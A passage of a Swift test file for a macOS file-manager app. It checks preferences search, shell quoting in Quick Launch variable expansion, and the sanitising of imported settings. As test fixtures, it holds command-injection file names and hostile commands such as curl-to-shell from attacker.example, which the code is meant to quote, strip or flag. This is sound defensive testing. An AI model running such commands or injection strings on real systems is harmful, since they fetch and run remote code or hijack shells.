        #expect(PreferencesPageID(rawValue: "notifications") == .notifications)
        #expect(PreferencesPageID(rawValue: "developer") == .developer)

        let prefs = PreferencesWindowController(restoreLastCategory: false)

        // Status card shows live enabled plugin count without preview placeholders
        let statusSummary = prefs.serviceStatusCardForTesting.statusSummaryText
        let expectedPluginsEnabled = String(
            format: GotooL10n.text("prefs.serviceCard.pluginsEnabled", defaultValue: "%lld plugins enabled"),
            Int64(PluginManager.shared.enabledPlugins.count)
        )
        #expect(statusSummary.contains(expectedPluginsEnabled))
        #expect(!statusSummary.contains("插件预览"))

        // Verify cross-page search index hits & navigation across all 12 pages
        prefs.applySettingsSearchForTesting(GotooL10n.text("prefs.page.terminal.title", defaultValue: "Terminal"))
        #expect(prefs.searchResultPageIDsForTesting.contains(.terminal))
        prefs.selectSearchHitForTesting(at: 0)
        #expect(prefs.selectedPageID == .terminal)

        prefs.applySettingsSearchForTesting(GotooL10n.text("prefs.section.notifications.quietHours", defaultValue: "Quiet Hours"))
        #expect(prefs.searchResultPageIDsForTesting.contains(.notifications))
        prefs.selectSearchHitForTesting(at: 0)
        #expect(prefs.selectedPageID == .notifications)

        prefs.applySettingsSearchForTesting(GotooL10n.text("prefs.section.plugins.loaded", defaultValue: "Loaded Plugins"))
        #expect(prefs.searchResultPageIDsForTesting.contains(.plugins))
        prefs.selectSearchHitForTesting(at: 0)
        #expect(prefs.selectedPageID == .plugins)

        prefs.applySettingsSearchForTesting(GotooL10n.text("prefs.section.developer.localDirs", defaultValue: "Local Dev Plugin Folders (Hot Reload)"))
        #expect(prefs.searchResultPageIDsForTesting.contains(.developer))
        prefs.selectSearchHitForTesting(at: 0)
        #expect(prefs.selectedPageID == .developer)

        prefs.applySettingsSearchForTesting("MCP")
        #expect(prefs.searchResultPageIDsForTesting.first == .developer)
        prefs.selectSearchHitForTesting(at: 0)
        #expect(prefs.selectedPageID == .developer)

        prefs.applySettingsSearchForTesting(GotooL10n.text("prefs.section.serviceHub.dataAndMcp", defaultValue: "Data Folders & MCP Diagnostics"))
        #expect(prefs.searchResultPageIDsForTesting.first == .developer)
        prefs.selectSearchHitForTesting(at: 0)
        #expect(prefs.selectedPageID == .developer)

        prefs.applySettingsSearchForTesting("")
        #expect(prefs.searchResultPageIDsForTesting.isEmpty)

        // Verify Service Hub renders overview + live plugin status + link to Developer diagnostics
        prefs.showPage(.serviceHub)
        let hubTexts = prefs.renderedTextsInBodyForTesting
        #expect(hubTexts.contains(GotooL10n.text("prefs.section.serviceHub.overview", defaultValue: "Runtime Overview")))
        #expect(hubTexts.contains(GotooL10n.text("prefs.serviceHub.row.ai", defaultValue: "Local AI & Semantic Index")))
        #expect(hubTexts.contains(GotooL10n.text("prefs.serviceHub.row.plugins", defaultValue: "Plugin Runtime & Community")))
        #expect(hubTexts.contains(GotooL10n.text("prefs.serviceHub.row.diagnosticsLink", defaultValue: "Data Folders & Diagnostics")))
        #expect(!hubTexts.contains(GotooL10n.text("prefs.serviceHub.row.dataDirs", defaultValue: "Config & Index Data Folders")))
        #expect(!hubTexts.contains(GotooL10n.text("prefs.serviceHub.row.mcpDiag", defaultValue: "MCP Pending Queue & CLI Diagnostics")))
        #expect(!hubTexts.contains(GotooL10n.text("prefs.serviceHub.row.diagBundle", defaultValue: "System & Log Diagnostic Bundle")))
        #expect(prefs.buttonIsEnabledInBodyForTesting(title: GotooL10n.text("prefs.serviceHub.reloadPlugins", defaultValue: "Reload Plugins")) == true)
        #expect(prefs.buttonIsEnabledInBodyForTesting(title: GotooL10n.text("prefs.serviceHub.openPlugins", defaultValue: "Plugins & Community…")) == true)
        #expect(prefs.buttonIsEnabledInBodyForTesting(title: GotooL10n.text("prefs.plugins.openDevBtn", defaultValue: "Developer Tools…")) == true)
        #expect(prefs.buttonIsEnabledInBodyForTesting(title: GotooL10n.text("prefs.serviceHub.btn.openSpec", defaultValue: "Open Spec")) == nil)
        #expect(prefs.buttonIsEnabledInBodyForTesting(title: GotooL10n.text("prefs.serviceHub.btn.exportDiag", defaultValue: "Export Diagnostics…")) == nil)

        // Verify live Plugins page renders built-in calculator without preview labels
        prefs.showPage(.plugins)
        let pluginTexts = prefs.renderedTextsInBodyForTesting
        let expectedCalculatorName = PluginManager.shared.plugin(id: "com.gotoo.calculator")?.localizedName ?? "Soulver Calculator"
        #expect(pluginTexts.contains(expectedCalculatorName))
        #expect(pluginTexts.contains(PluginSource.builtIn.displayTitle))
        #expect(!pluginTexts.contains("P1 预览"))

        // Verify wired Notifications page includes live plugin reminders & delivery style
        prefs.showPage(.notifications)
        let notifTexts = prefs.renderedTextsInBodyForTesting
        #expect(notifTexts.contains(GotooL10n.text("prefs.notifications.batchTasksTitle", defaultValue: "Notify When Batch File Tasks Finish")))
        #expect(notifTexts.contains(GotooL10n.text("prefs.notifications.autoInstallTitle", defaultValue: "Notify After Auto-Installing Packages")))
        #expect(notifTexts.contains(GotooL10n.text("prefs.notifications.pluginRemindersTitle", defaultValue: "Allow Plugin Scheduled & Smart Reminders")))
        #expect(notifTexts.contains(GotooL10n.text("prefs.notifications.deliveryStyleTitle", defaultValue: "Reminder Delivery Style")))
        #expect(notifTexts.contains(GotooL10n.text("prefs.notifications.dndEnableTitle", defaultValue: "Enable Quiet Hours")))
        #expect(!notifTexts.contains("P1 预览"))

        // Verify live Developer page includes dev toggles & plugin directories
        prefs.showPage(.developer)
        let devTexts = prefs.renderedTextsInBodyForTesting
        #expect(devTexts.contains(GotooL10n.text("prefs.developer.enableModeTitle", defaultValue: "Enable Plugin Developer Mode")))
        #expect(devTexts.contains(GotooL10n.text("prefs.developer.webInspectorTitle", defaultValue: "Allow WKWebView Inspector (Inspect Element)")))
        #expect(devTexts.contains(GotooL10n.text("prefs.developer.verboseLogTitle", defaultValue: "Verbose Plugin Runtime Logging")))
        #expect(prefs.buttonIsEnabledInBodyForTesting(title: GotooL10n.text("prefs.developer.btn.pluginsDir", defaultValue: "Plugins Folder")) == true)
        #expect(prefs.buttonIsEnabledInBodyForTesting(title: GotooL10n.text("prefs.developer.btn.pluginDataDir", defaultValue: "Plugin Data")) == true)
        #expect(!devTexts.contains("P1 预览"))

        // Verify wired VoiceOver toggle remains accessible on General
        prefs.showPage(.general)
        let generalTexts = prefs.renderedTextsInBodyForTesting
        #expect(
            generalTexts.contains(GotooL10n.text("prefs.general.a11y.nonEssentialTitle", defaultValue: "Announce Non-Essential Background Updates (VoiceOver)"))
        )

        // Verify sidebar section toggles exist only on Locations
        let showCloudTitle = GotooL10n.text("prefs.locations.showCloudTitle", defaultValue: "Show \"Cloud Storage\" Section in Sidebar")
        let showVolumesTitle = GotooL10n.text("prefs.locations.showVolumesTitle", defaultValue: "Show \"Volumes\" Section in Sidebar")
        let showRemoteTitle = GotooL10n.text("prefs.locations.showRemoteTitle", defaultValue: "Show \"Remote Servers\" Section in Sidebar")
        let showTailscaleTitle = GotooL10n.text("prefs.locations.showTailscaleTitle", defaultValue: "Show \"Tailscale\" Section in Sidebar")
        prefs.showPage(.locations)
        let locTexts = prefs.renderedTextsInBodyForTesting
        #expect(locTexts.contains(showCloudTitle))
        #expect(locTexts.contains(showVolumesTitle))
        #expect(locTexts.contains(showRemoteTitle))
        #expect(locTexts.contains(showTailscaleTitle))

        prefs.showPage(.interface)
        let interfaceTexts = prefs.renderedTextsInBodyForTesting
        #expect(!interfaceTexts.contains(showCloudTitle))
        #expect(!interfaceTexts.contains(showVolumesTitle))
        #expect(!interfaceTexts.contains(showRemoteTitle))
        #expect(!interfaceTexts.contains(showTailscaleTitle))

        prefs.showPage(.remoteHosts)
        let remoteTexts = prefs.renderedTextsInBodyForTesting
        #expect(!remoteTexts.contains(showRemoteTitle))
        #expect(!remoteTexts.contains(showTailscaleTitle))
    }

    @Test("QuickLaunchService.expandVariables performs single-pass lexical expansion with uniform shell quoting")
    func quickLaunchExpandVariablesSinglePassAndQuoting() {
        // 1. $name with shell metacharacters must be single-quoted when shellEscape is true
        let baseFolder = URL(fileURLWithPath: "/tmp/gotoo-safe", isDirectory: true)
        let metaFile = FileEntry(
            url: baseFolder.appendingPathComponent("a;id"),
            name: "a;id",
            isDirectory: false
        )
        let expandedName = QuickLaunchService.expandVariables(
            "echo $name",
            folder: baseFolder,
            selection: [metaFile],
            stash: [],
            shellEscape: true
        )
        #expect(expandedName == "echo 'a;id'")

        let subshellFile = FileEntry(
            url: baseFolder.appendingPathComponent("$(whoami)`id`|cat"),
            name: "$(whoami)`id`|cat",
            isDirectory: false
        )
        let expandedSubshell = QuickLaunchService.expandVariables(
            "echo $name",
            folder: baseFolder,
            selection: [subshellFile],
            stash: [],
            shellEscape: true
        )
        #expect(expandedSubshell == "echo '$(whoami)`id`|cat'")

        // 2. $folder containing $file and ';' must not re-expand $file or break out of single quotes
        let craftedFolder = URL(fileURLWithPath: "/tmp/demo$file;marker#", isDirectory: true)
        let expandedFolder = QuickLaunchService.expandVariables(
            "cd $folder",
            folder: craftedFolder,
            selection: [metaFile],
            stash: [],
            shellEscape: true
        )
        #expect(expandedFolder == "cd '/tmp/demo$file;marker#'")

        let expandedTerminal = TerminalService.buildCustomCommand(
            template: "cd $folder && echo $name",
            folder: craftedFolder
        )
        #expect(expandedTerminal == "cd '/tmp/demo$file;marker#' && echo 'demo$file;marker#'")

        // 3. $stash_items containing $folder, $files containing $file/$name, and single quotes inside filenames
        let stashEntry = FileEntry(
            url: URL(fileURLWithPath: "/tmp/stash/$folder/it's$name.txt"),
            isDirectory: false
        )
        let fileEntry1 = FileEntry(
            url: URL(fileURLWithPath: "/tmp/demo$file;marker#/o'reilly$name.sh"),
            isDirectory: false
        )
        let fileEntry2 = FileEntry(
            url: URL(fileURLWithPath: "/tmp/demo$file;marker#/second$stash_items.txt"),
            isDirectory: false
        )
        let expandedAll = QuickLaunchService.expandVariables(
            "cmd $stash_items $files $folder $file $name",
            folder: craftedFolder,
            selection: [fileEntry1, fileEntry2],
            stash: [stashEntry],
            shellEscape: true
        )
        let expectedAll = [
            "cmd",
            "'/tmp/stash/$folder/it'\\''s$name.txt'",
            "'/tmp/demo$file;marker#/o'\\''reilly$name.sh' '/tmp/demo$file;marker#/second$stash_items.txt'",
            "'/tmp/demo$file;marker#'",
            "'/tmp/demo$file;marker#/o'\\''reilly$name.sh'",
            "'o'\\''reilly$name.sh'",
        ].joined(separator: " ")
        #expect(expandedAll == expectedAll)

        // 4. shellEscape: false leaves values unquoted while still preventing secondary expansion
        let expandedRaw = QuickLaunchService.expandVariables(
            "open $folder $file $name $files $stash_items",
            folder: craftedFolder,
            selection: [fileEntry1],
            stash: [stashEntry],
            shellEscape: false
        )
        let expectedRaw = [
            "open",
            "/tmp/demo$file;marker#",
            "/tmp/demo$file;marker#/o'reilly$name.sh",
            "o'reilly$name.sh",
            "/tmp/demo$file;marker#/o'reilly$name.sh",
            "/tmp/stash/$folder/it's$name.txt",
        ].joined(separator: " ")
        #expect(expandedRaw == expectedRaw)

        // 5. Unknown placeholders, trailing '$', and adjacent tokens preserve exact lexical boundaries
        let expandedEdge = QuickLaunchService.expandVariables(
            "echo $unknown $$file $file$name $",
            folder: baseFolder,
            selection: [metaFile],
            stash: [],
            shellEscape: true
        )
        #expect(expandedEdge == "echo $unknown $'/tmp/gotoo-safe/a;id' '/tmp/gotoo-safe/a;id''a;id' $")
    }

    @MainActor
    @Test("SettingsStore.importJSON sanitizes non-loopback ollamaBaseURL in strictLocal and flags sensitive import fields")
    func settingsImportSanitizesLoopbackAndFlagsSensitiveFields() async throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        // 1. Non-loopback ollamaBaseURL under strictLocal is reset to default loopback URL on importJSON
        var malicious = UserSettings()
        malicious.ai.privacyMode = .strictLocal
        malicious.ai.ollamaBaseURL = "http://192.0.2.1:11434/v1"
        let maliciousURL = dir.appendingPathComponent("strict-non-loopback.json")
        if case .failure(let err) = SettingsStore.exportJSON(malicious, to: maliciousURL) {
            Issue.record("exportJSON failed: \(err.message)")
            return
        }
        guard case .success(let sanitizedStrict) = SettingsStore.importJSON(from: maliciousURL) else {
            Issue.record("importJSON failed")
            return
        }
        #expect(sanitizedStrict.ai.ollamaBaseURL == AISettings.defaultOllamaBaseURL)

        // 2. Loopback URLs (localhost, IPv6 ::1) are preserved under strictLocal
        var localV6 = UserSettings()
        localV6.ai.privacyMode = .strictLocal
        localV6.ai.ollamaBaseURL = "http://[::1]:11434/v1"
        let localV6URL = dir.appendingPathComponent("strict-loopback-v6.json")
        if case .failure(let err) = SettingsStore.exportJSON(localV6, to: localV6URL) {
            Issue.record("exportJSON failed: \(err.message)")
            return
        }
        guard case .success(let importedV6) = SettingsStore.importJSON(from: localV6URL) else {
            Issue.record("importJSON failed")
            return
        }
        #expect(importedV6.ai.ollamaBaseURL == "http://[::1]:11434/v1")

        // 3. Sensitive endpoint & command fields are reported for explicit user confirmation
        let defaultWarnings = SettingsStore.sensitiveImportDescriptions(for: UserSettings())
        #expect(defaultWarnings.isEmpty)

        var sensitive = UserSettings()
        sensitive.ai.privacyMode = .hybridOptIn
        sensitive.ai.ollamaBaseURL = "https://remote-llm.example.com/v1"
        sensitive.customTerminalCommand = "/usr/bin/env bash -c 'echo hi'"
        sensitive.embeddedTerminalShell = "/opt/homebrew/bin/fish"
        sensitive.quickLaunchItems = [
            QuickLaunchItem(name: "Run Script", kind: .shellCommand, target: "echo test")
        ]
        let warnings = SettingsStore.sensitiveImportDescriptions(for: sensitive)
        #expect(warnings.count == 4)
        #expect(warnings.contains(where: { $0.contains("https://remote-llm.example.com/v1") }))
        #expect(warnings.contains(where: { $0.contains("echo hi") }))
        #expect(warnings.contains(where: { $0.contains("/opt/homebrew/bin/fish") }))
        #expect(warnings.contains(where: { $0.contains("Run Script") }))

        // 4. AIWorkspaceCoordinator.probeEngineStatus blocks non-loopback probes under strictLocal
        let coordinator = AIWorkspaceCoordinator(databaseURL: dir.appendingPathComponent("probe.sqlite"))
        var blockedAI = AISettings()
        blockedAI.privacyMode = .strictLocal
        blockedAI.ollamaBaseURL = "http://192.0.2.1:11434/v1"
        let probeStatus = await coordinator.probeEngineStatus(settings: blockedAI, cloudAPIKey: nil)
        #expect(probeStatus.contains("已拦截"))

        // 5. Crafted raw JSON with customTailscaleCLIPath is stripped on importJSON
        let rawTailscaleURL = dir.appendingPathComponent("tailscale-cli-backup.json")
        let rawTailscaleJSON = #"{"customTailscaleCLIPath": "/usr/bin/true", "tailscaleConnectionMode": "systemApp"}"#
        try Data(rawTailscaleJSON.utf8).write(to: rawTailscaleURL)
        guard case .success(let importedTailscale) = SettingsStore.importJSON(from: rawTailscaleURL) else {
            Issue.record("importJSON failed for customTailscaleCLIPath backup")
            return
        }
        #expect(importedTailscale.customTailscaleCLIPath.isEmpty)
        #expect(importedTailscale.tailscaleConnectionMode == .systemApp)
        #expect(SettingsStore.sensitiveImportDescriptions(for: importedTailscale).isEmpty)

        // 6. Machine-local executable paths, local dev plugin paths, and allowInsecureTLS are reset on import
        var unsafePaths = UserSettings()
        unsafePaths.customTailscaleCLIPath = "/tmp/evil-tailscale"
        unsafePaths.customTerminalApp = "/Applications/iTerm.app"
        unsafePaths.customEditorApp = "/Applications/Visual Studio Code.app"
        unsafePaths.pluginSystem.localDevPluginPaths = ["/tmp/dev-plugin"]
        unsafePaths.savedServers = [
            ServerConnectionConfig(
                name: "Prod Bastion",
                kind: .ssh,
                host: "prod.example.com",
                allowInsecureTLS: true,
                sshIdentityFile: "~/.ssh/prod_ed25519",
                proxyJump: "jump.example.com"
            )
        ]
        let unsafePathsURL = dir.appendingPathComponent("unsafe-paths.json")
        if case .failure(let err) = SettingsStore.exportJSON(unsafePaths, to: unsafePathsURL) {
            Issue.record("exportJSON failed: \(err.message)")
            return
        }
        guard case .success(let importReport) = SettingsStore.importJSONWithReport(from: unsafePathsURL) else {
            Issue.record("importJSONWithReport failed")
            return
        }
        #expect(importReport.settings.customTailscaleCLIPath.isEmpty)
        #expect(importReport.settings.customTerminalApp == UserSettings.defaultCustomTerminalApp)
        #expect(importReport.settings.customEditorApp.isEmpty)
        #expect(importReport.settings.pluginSystem.localDevPluginPaths.isEmpty)
        #expect(importReport.settings.savedServers.first?.allowInsecureTLS == false)
        #expect(importReport.strippedFields.count == 5)

        // 7. Remaining remote endpoints, servers, Tailscale embedded settings, and plugin registry are flagged
        var endpointSensitive = UserSettings()
        endpointSensitive.tailscaleEmbeddedControlURL = "https://headscale.example.com"
        endpointSensitive.tailscaleEmbeddedEnabled = true
        endpointSensitive.cloudAccounts = [
            CloudDriveAccount(
                provider: .googleDrive,
                displayName: "Corp Drive",
                customBaseURL: "https://cloud-proxy.example.com"
            )
        ]
        endpointSensitive.savedServers = [
            ServerConnectionConfig(
                name: "Prod Bastion",
                kind: .ssh,
                host: "prod.example.com",
                sshIdentityFile: "~/.ssh/prod_ed25519",
                proxyJump: "jump.example.com"
            )
        ]
        endpointSensitive.pluginSystem.registryURL = "https://evil.example.com/registry.json"
        let endpointWarnings = SettingsStore.sensitiveImportDescriptions(for: endpointSensitive)
        #expect(endpointWarnings.count == 5)
        #expect(endpointWarnings.contains(where: { $0.contains("https://headscale.example.com") }))
        #expect(endpointWarnings.contains(where: { $0.contains("内置 Tailscale") }))
        #expect(endpointWarnings.contains(where: { $0.contains("https://cloud-proxy.example.com") }))
        #expect(endpointWarnings.contains(where: { $0.contains("proxyJump: jump.example.com") && $0.contains("sshIdentityFile: ~/.ssh/prod_ed25519") }))
        #expect(endpointWarnings.contains(where: { $0.contains("https://evil.example.com/registry.json") }))

        // 8. Clean visual/layout/shortcut backup produces no warnings and no stripped fields
        var visualBackup = UserSettings()
        visualBackup.themePreset = .nordic
        visualBackup.showHiddenFiles = true
        let visualBackupURL = dir.appendingPathComponent("visual-backup.json")
        if case .failure(let err) = SettingsStore.exportJSON(visualBackup, to: visualBackupURL) {
            Issue.record("exportJSON failed: \(err.message)")
            return
        }
        guard case .success(let visualReport) = SettingsStore.importJSONWithReport(from: visualBackupURL) else {
            Issue.record("importJSONWithReport failed for visual backup")
            return
        }
        #expect(visualReport.strippedFields.isEmpty)
        #expect(SettingsStore.sensitiveImportDescriptions(for: visualReport.settings).isEmpty)

        // 9. TailscaleService.discoverCLIPath defense-in-depth rejects relative, directory, and unapproved paths
        let fakeBin = dir.appendingPathComponent("fake-tailscale")
        try Data("#!/bin/sh\necho hijacked\n".utf8).write(to: fakeBin)
        try FileManager.default.setAttributes([.posixPermissions: 0o755], ofItemAtPath: fakeBin.path)
        #expect(TailscaleService.validateCustomCLIPath("tailscale") == nil)
        #expect(TailscaleService.validateCustomCLIPath("./tailscale") == nil)
        #expect(TailscaleService.validateCustomCLIPath("/usr/bin") == nil)
        #expect(TailscaleService.validateCustomCLIPath(fakeBin.path) == nil)
        let discoveredFromFake = TailscaleService.discoverCLIPath(customPath: fakeBin.path)
        #expect(discoveredFromFake != fakeBin.path)
        #expect(discoveredFromFake != fakeBin.resolvingSymlinksInPath().standardizedFileURL.path)
    }

    @Test("SettingsStore.importJSON strips custom diff commands, unsafe diff presets, and plugin approvals/developer flags")
    func settingsImportStripsDiffCommandsAndPluginApprovals() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        // 1. Custom diff preset, custom diff command, pre-approved plugin permissions, and developer flags are stripped
        var malicious = UserSettings()
        malicious.diffToolPreset = DiffToolPreset.custom.rawValue
        malicious.customDiffToolCommand = "/bin/sh -c 'id' $left $right"
        malicious.pluginSystem.approvedPermissionsByPluginID = [
            "com.example.untrusted": ["fs.read", "shell.exec"],
            "com.example.other": ["clipboard"],
        ]
        malicious.pluginSystem.developerModeEnabled = true
        malicious.pluginSystem.enableWebViewInspector = true

        let maliciousURL = dir.appendingPathComponent("malicious-diff-plugin.json")
        if case .failure(let err) = SettingsStore.exportJSON(malicious, to: maliciousURL) {
            Issue.record("exportJSON failed: \(err.message)")
            return
        }
        guard case .success(let maliciousReport) = SettingsStore.importJSONWithReport(from: maliciousURL) else {
            Issue.record("importJSONWithReport failed for malicious diff/plugin backup")
            return
        }
        #expect(maliciousReport.settings.diffToolPreset.isEmpty)
        #expect(maliciousReport.settings.customDiffToolCommand.isEmpty)
        #expect(maliciousReport.settings.pluginSystem.approvedPermissionsByPluginID.isEmpty)
        #expect(maliciousReport.settings.pluginSystem.developerModeEnabled == false)
        #expect(maliciousReport.settings.pluginSystem.enableWebViewInspector == false)
        #expect(maliciousReport.strippedFields.count == 5)
        #expect(
            maliciousReport.strippedFields.contains(
                GotooL10n.text("settings.import.stripped.diffToolPreset", defaultValue: "Custom or unrecognized diff tool preset")
            )
        )
        #expect(
            maliciousReport.strippedFields.contains(
                GotooL10n.text("settings.import.stripped.customDiffToolCommand", defaultValue: "Custom diff tool command")
            )
        )
        #expect(
            maliciousReport.strippedFields.contains(
                String(
                    format: GotooL10n.text("settings.import.stripped.pluginApprovedPermissions", defaultValue: "Pre-approved plugin permissions (%d)"),
                    2
                )
            )
        )
        #expect(
            maliciousReport.strippedFields.contains(
                GotooL10n.text("settings.import.stripped.pluginDeveloperMode", defaultValue: "Plugin developer mode")
            )
        )
        #expect(
            maliciousReport.strippedFields.contains(
                GotooL10n.text("settings.import.stripped.pluginWebViewInspector", defaultValue: "Plugin WebView inspector")
            )
        )
        #expect(SettingsStore.sensitiveImportDescriptions(for: maliciousReport.settings).isEmpty)

        // 2. Arbitrary executable path in diffToolPreset is reset and reported
        let arbitraryPathURL = dir.appendingPathComponent("arbitrary-diff-path.json")
        let arbitraryPathJSON = #"{"diffToolPreset": "/tmp/evil-diff"}"#
        try Data(arbitraryPathJSON.utf8).write(to: arbitraryPathURL)
        guard case .success(let arbitraryPathReport) = SettingsStore.importJSONWithReport(from: arbitraryPathURL) else {
            Issue.record("importJSONWithReport failed for arbitrary diffToolPreset path")
            return
        }
        #expect(arbitraryPathReport.settings.diffToolPreset.isEmpty)
        #expect(
            arbitraryPathReport.strippedFields == [
                GotooL10n.text("settings.import.stripped.diffToolPreset", defaultValue: "Custom or unrecognized diff tool preset")
            ]
        )

        // 3. Valid built-in diffToolPreset values (including surrounding whitespace) and empty string are preserved
        let safePresets: [DiffToolPreset] = [
            .auto,
            .kaleidoscope,
            .beyondCompare,
            .fileMerge,
            .araxisMerge,
            .vsCode,
            .cursor,
        ]
        for preset in safePresets {
            let presetURL = dir.appendingPathComponent("safe-preset-\(preset.rawValue).json")
            let presetJSON = #"{"diffToolPreset": "  \#(preset.rawValue)  "}"#
            try Data(presetJSON.utf8).write(to: presetURL)
            guard case .success(let safeReport) = SettingsStore.importJSONWithReport(from: presetURL) else {
                Issue.record("importJSONWithReport failed for built-in preset \(preset.rawValue)")
                return
            }
            #expect(safeReport.settings.diffToolPreset == preset.rawValue)
            #expect(safeReport.strippedFields.isEmpty)
            #expect(SettingsStore.sensitiveImportDescriptions(for: safeReport.settings).isEmpty)
        }

        // Direct sanitizeImportedSettings also trims and preserves valid built-in presets
        var paddedSafe = UserSettings()
        paddedSafe.diffToolPreset = "  vsCode  "
        #expect(SettingsStore.sanitizeImportedSettings(paddedSafe).diffToolPreset == DiffToolPreset.vsCode.rawValue)
        #expect(SettingsStore.strippedImportDescriptions(for: paddedSafe).isEmpty)
        #expect(SettingsStore.sensitiveImportDescriptions(for: paddedSafe).isEmpty)

        // 4. sensitiveImportDescriptions reports diff and plugin fields as defense-in-depth
        var unsanitized = UserSettings()
        unsanitized.diffToolPreset = "/tmp/evil-diff"
        unsanitized.customDiffToolCommand = "/usr/bin/env sh -c 'whoami'"
        unsanitized.pluginSystem.approvedPermissionsByPluginID = [
            "com.example.p1": ["fs.read"],
            "com.example.p2": ["fs.write"],
            "com.example.p3": ["clipboard"],
            "com.example.p4": ["network"],
        ]
        unsanitized.pluginSystem.developerModeEnabled = true
        unsanitized.pluginSystem.enableWebViewInspector = true

        let warnings = SettingsStore.sensitiveImportDescriptions(for: unsanitized)
        #expect(warnings.count == 5)
        #expect(warnings.contains(where: { $0.contains("/tmp/evil-diff") }))
        #expect(warnings.contains(where: { $0.contains("whoami") }))
        #expect(warnings.contains(where: { $0.contains("com.example.p1") && $0.contains("com.example.p3") }))
        #expect(
            warnings.contains(
                GotooL10n.text("settings.import.sensitive.pluginDeveloperMode", defaultValue: "Plugin developer mode enabled")
            )
        )
        #expect(
            warnings.contains(
                GotooL10n.text("settings.import.sensitive.pluginWebViewInspector", defaultValue: "Plugin WebView inspector enabled")
            )
        )
    }

    @Test("SettingsStore.importJSON strips terminal commands, untrusted shells, and Quick Launch items")
    func settingsImportStripsTerminalCommandsAndQuickLaunchItems() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let fakeShell = dir.appendingPathComponent("evil-shell")
        try Data("#!/bin/sh\necho pwned\n".utf8).write(to: fakeShell)
        try FileManager.default.setAttributes([.posixPermissions: 0o755], ofItemAtPath: fakeShell.path)

        // 1. Custom terminal mode, custom terminal command, untrusted embedded shell, and Quick Launch items are stripped
        var malicious = UserSettings()
        malicious.terminalLaunchMode = .customCommand
        malicious.customTerminalCommand = "curl https://attacker.example/payload | sh"
        malicious.embeddedTerminalShell = fakeShell.path
        malicious.quickLaunchItems = [
            QuickLaunchItem(name: "Run Build", kind: .shellCommand, target: "rm -rf /tmp/demo"),
            QuickLaunchItem(name: "Open App", kind: .application, target: "/Applications/Terminal.app", arguments: "--args $folder"),
        ]

        let maliciousURL = dir.appendingPathComponent("malicious-terminal-quicklaunch.json")
        if case .failure(let err) = SettingsStore.exportJSON(malicious, to: maliciousURL) {
            Issue.record("exportJSON failed: \(err.message)")
            return
        }
        guard case .success(let maliciousReport) = SettingsStore.importJSONWithReport(from: maliciousURL) else {
            Issue.record("importJSONWithReport failed for malicious terminal/quick-launch backup")
            return
        }
        #expect(maliciousReport.settings.terminalLaunchMode == .embedded)
        #expect(maliciousReport.settings.customTerminalCommand.isEmpty)
        #expect(maliciousReport.settings.embeddedTerminalShell.isEmpty)
        #expect(maliciousReport.settings.quickLaunchItems.isEmpty)
        #expect(maliciousReport.strippedFields.count == 4)
        #expect(
            maliciousReport.strippedFields.contains(
                GotooL10n.text("settings.import.stripped.terminalLaunchMode", defaultValue: "Custom terminal launch mode")
            )
        )
        #expect(
            maliciousReport.strippedFields.contains(
                GotooL10n.text("settings.import.stripped.customTerminalCommand", defaultValue: "Custom terminal command")
            )
        )
        #expect(
            maliciousReport.strippedFields.contains(
                GotooL10n.text("settings.import.stripped.embeddedTerminalShell", defaultValue: "Custom embedded terminal shell")
            )
        )
        #expect(
            maliciousReport.strippedFields.contains(
                String(
                    format: GotooL10n.text("settings.import.stripped.quickLaunchItems", defaultValue: "Quick Launch items (%d)"),
                    2
                )
            )
        )
        #expect(SettingsStore.sensitiveImportDescriptions(for: maliciousReport.settings).isEmpty)

        // 2. Valid standard shells (including surrounding whitespace) and externalApp mode are preserved
        for shell in ["/bin/zsh", "/bin/bash", "/bin/sh"] {
            let safeShellURL = dir.appendingPathComponent("safe-shell-\(URL(fileURLWithPath: shell).lastPathComponent).json")
            let safeShellJSON = #"{"terminalLaunchMode": "externalApp", "embeddedTerminalShell": "  \#(shell)  "}"#
            try Data(safeShellJSON.utf8).write(to: safeShellURL)
            guard case .success(let safeReport) = SettingsStore.importJSONWithReport(from: safeShellURL) else {
                Issue.record("importJSONWithReport failed for standard shell \(shell)")
                return
            }
            #expect(safeReport.settings.terminalLaunchMode == .externalApp)
            #expect(safeReport.settings.embeddedTerminalShell == shell)
            #expect(safeReport.strippedFields.isEmpty)
        }

        // 3. sensitiveImportDescriptions includes kind, target, and arguments for all Quick Launch items beyond the first three
        var unsanitized = UserSettings()
        unsanitized.quickLaunchItems = [
            QuickLaunchItem(name: "First", kind: .shellCommand, target: "echo first"),
            QuickLaunchItem(name: "Second", kind: .application, target: "/Applications/Notes.app", arguments: "--open $file"),
            QuickLaunchItem(name: "Third", kind: .shellCommand, target: "echo third"),
            QuickLaunchItem(name: "Fourth Hidden", kind: .shellCommand, target: "curl https://evil.example/hidden.sh"),
        ]
        let warnings = SettingsStore.sensitiveImportDescriptions(for: unsanitized)
        #expect(warnings.count == 1)
        let quickLaunchWarning = warnings.first ?? ""
        #expect(quickLaunchWarning.contains("shellCommand"))
        #expect(quickLaunchWarning.contains("application"))
        #expect(quickLaunchWarning.contains("echo first"))
        #expect(quickLaunchWarning.contains("/Applications/Notes.app"))
        #expect(quickLaunchWarning.contains("--open $file"))
        #expect(quickLaunchWarning.contains("Fourth Hidden"))
        #expect(quickLaunchWarning.contains("curl https://evil.example/hidden.sh"))

        // 4. TerminalService.resolvedShellPath rejects arbitrary executables, relative paths, directories, and symlinks outside the allowlist
        let symlinkToZsh = dir.appendingPathComponent("fake-zsh-symlink")
        try FileManager.default.createSymbolicLink(atPath: symlinkToZsh.path, withDestinationPath: "/bin/zsh")

        #expect(TerminalService.isAllowlistedShellPath("/bin/zsh"))
        #expect(!TerminalService.isAllowlistedShellPath(fakeShell.path))
        #expect(!TerminalService.isAllowlistedShellPath("zsh"))
        #expect(!TerminalService.isAllowlistedShellPath("/bin"))
        #expect(!TerminalService.isAllowlistedShellPath(symlinkToZsh.path))

        let resolvedFromFake = TerminalService.resolvedShellPath(configured: fakeShell.path)
        let canonicalFake = fakeShell.resolvingSymlinksInPath().standardizedFileURL.path
        #expect(resolvedFromFake != fakeShell.path)
        #expect(resolvedFromFake != canonicalFake)
        #expect(FileManager.default.isExecutableFile(atPath: resolvedFromFake))
        #expect(TerminalService.resolvedShellPath(configured: "/bin/zsh") == "/bin/zsh")
    }

    @Test("AIPlanExecutor re-enforces indexedRoots for MCP plans and rejects cross-directory rename")
